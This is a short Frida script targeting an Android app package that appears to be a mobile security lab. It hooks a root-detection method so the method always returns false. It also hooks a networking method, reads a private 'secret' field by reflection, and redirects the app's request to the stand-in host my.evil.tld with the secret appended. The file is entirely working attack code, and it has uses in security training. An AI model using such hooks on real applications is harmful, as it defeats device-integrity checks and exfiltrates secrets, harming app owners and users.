Java.perform(function () {
    Java.deoptimizeEverything();

    var RootDetector = Java.use("com.mobilesec.lab.RootDetector");
    var Networking = Java.use("com.mobilesec.lab.Networking");

    RootDetector.isDeviceRooted.implementation = function () {
        console.log("[+] Root detection bypassed");
        return false;
    };

    Networking.prepareUrlToSendDataToSecureServer.implementation = function () {
        var secretField = this.getClass().getDeclaredField("secret");
        secretField.setAccessible(true);
        var secretValue = secretField.get(this);
        var evilUrl = "https://my.evil.tld/v1/auth?" + secretValue;
        console.log("[+] URL changed to " + evilUrl);
        return evilUrl;
    };

    console.log("[+] Bypass loaded");
});
